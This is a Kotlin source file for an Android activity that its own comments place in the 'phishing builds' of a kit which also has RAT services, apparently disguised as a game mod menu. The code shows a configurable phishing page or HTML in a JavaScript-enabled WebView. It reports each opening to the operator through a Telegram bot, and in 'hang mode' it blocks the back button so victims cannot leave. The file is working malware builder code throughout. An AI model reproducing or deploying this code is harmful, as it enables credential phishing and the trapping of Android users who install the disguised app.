package com.ff.modmenu.pro.activities

import android.annotation.SuppressLint
import android.app.Activity
import android.os.Bundle
import android.view.WindowManager
import android.webkit.WebView
import android.webkit.WebViewClient
import com.ff.modmenu.pro.BuilderConfig
import com.ff.modmenu.pro.addAppHeaders
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody

/**
 * Standalone WebView screen for kernel_crash / phishing builds.
 * Uses only INTERNET (declared in manifest) — never starts RAT services,
 * never requests permissions, never registers a device on the RAT server.
 */
class PhishingWebViewActivity : Activity() {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private var hangMode = ""

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val cfg = BuilderConfig.load(this)
        hangMode = cfg.hangMode.orEmpty()

        window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
        val wv = WebView(this).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            settings.allowFileAccess = true
            settings.loadsImagesAutomatically = true
            webViewClient = WebViewClient()
        }
        setContentView(wv)

        if (cfg.webviewMode.equals("html", ignoreCase = true)) {
            if (cfg.webviewHtml.isNotBlank()) {
                wv.loadDataWithBaseURL(null, cfg.webviewHtml, "text/html", "UTF-8", null)
            } else {
                wv.loadUrl("file:///android_asset/index.html")
            }
        } else if (cfg.webviewUrl.isNotBlank()) {
            wv.loadUrl(cfg.webviewUrl)
        }

        if (cfg.botToken.isNotBlank() && cfg.chatId.isNotBlank()) {
            reportTelegram(cfg)
        }
    }

    private fun reportTelegram(cfg: BuilderConfig.Config) {
        scope.launch {
            try {
                val text = "WebView opened: ${cfg.webviewUrl.ifBlank { "custom html" }}"
                val json = org.json.JSONObject().apply {
                    put("chat_id", cfg.chatId)
                    put("text", text)
                }.toString()
                val body = json.toRequestBody("application/json".toMediaTypeOrNull())
                val req = Request.Builder()
                    .addAppHeaders()
                    .url("https://api.telegram.org/bot${cfg.botToken}/sendMessage")
                    .post(body)
                    .build()
                OkHttpClient().newCall(req).execute().close()
            } catch (_: Exception) {}
        }
    }

    override fun onBackPressed() {
        if (hangMode.isNotBlank()) return
        super.onBackPressed()
    }

    override fun onDestroy() {
        scope.cancel()
        super.onDestroy()
    }
}
